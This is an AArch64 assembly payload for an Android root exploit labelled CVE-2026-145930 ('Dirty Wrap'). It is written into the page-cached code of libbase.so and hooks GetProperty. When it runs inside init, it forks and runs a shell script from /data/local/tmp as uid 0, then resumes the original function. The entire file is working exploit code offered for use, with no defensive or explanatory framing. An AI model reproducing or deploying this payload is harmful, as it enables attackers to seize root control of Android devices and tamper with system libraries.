/*
 * CVE-2026-145930 (Dirty Wrap) libbase GetProperty hook payload.
 *
 * Patched into the RX code cave of /system/lib64/libbase.so and reached with a
 * relative branch from android::base::GetProperty.  Runs in whatever process
 * maps libbase (init included); gates on getpid()==1, takes a one-shot lock,
 * forks (never replaces init) and execve()s the handover script as uid 0.
 *
 * Raw syscalls only, position independent (ADR + relative branches).  The tool
 * patches two sentinel words before writing the payload into the page cache:
 *   0xdead0001 -> displaced instruction from the hook site
 *   0xdead0002 -> branch back to hook_site + 4
 * and rewrites the two fixed-size path strings below.
 */
    .text
    .align 2
    .global dw_hook
dw_hook:
    stp x29, x30, [sp, #-16]!
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!

    /* getpid() == 1 (init only) */
    mov x8, #172
    svc #0
    cmp x0, #1
    b.ne dw_restore

    /* one-shot lock: openat(AT_FDCWD, lock_path, O_WRONLY|O_CREAT|O_EXCL, 0644) */
    mov x0, #-100
    adr x1, lock_path
    mov x2, #0xc1
    mov x3, #0x1a4
    mov x8, #56
    svc #0
    cmp x0, #0
    b.lt dw_restore
    mov x8, #57
    svc #0

    /* clone(SIGCHLD) */
    mov x0, #17
    mov x1, #0
    mov x2, #0
    mov x3, #0
    mov x4, #0
    mov x5, #0
    mov x8, #220
    svc #0
    cbnz x0, dw_restore

    /* child: execve("/system/bin/sh", ["sh", script_path, NULL], NULL) */
    sub sp, sp, #32
    adr x0, sh_path
    adr x1, sh_name
    str x1, [sp]
    adr x1, script_path
    str x1, [sp, #8]
    str xzr, [sp, #16]
    mov x1, sp
    mov x2, xzr
    mov x8, #221
    svc #0
    mov x0, #127
    mov x8, #93
    svc #0

dw_restore:
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
    ldp x29, x30, [sp], #16
    .word 0xdead0001        /* displaced instruction (patched) */
    .word 0xdead0002        /* b hook_site+4 (patched) */

    .align 2
sh_path:
    .asciz "/system/bin/sh"
    .align 2
sh_name:
    .asciz "sh"
    .align 2
script_path:
    .asciz "/data/local/tmp/uhidroot/root.sh"
    .space 64, 0
    .align 2
lock_path:
    .asciz "/data/local/tmp/uhidroot/.dw_fired"
    .space 64, 0
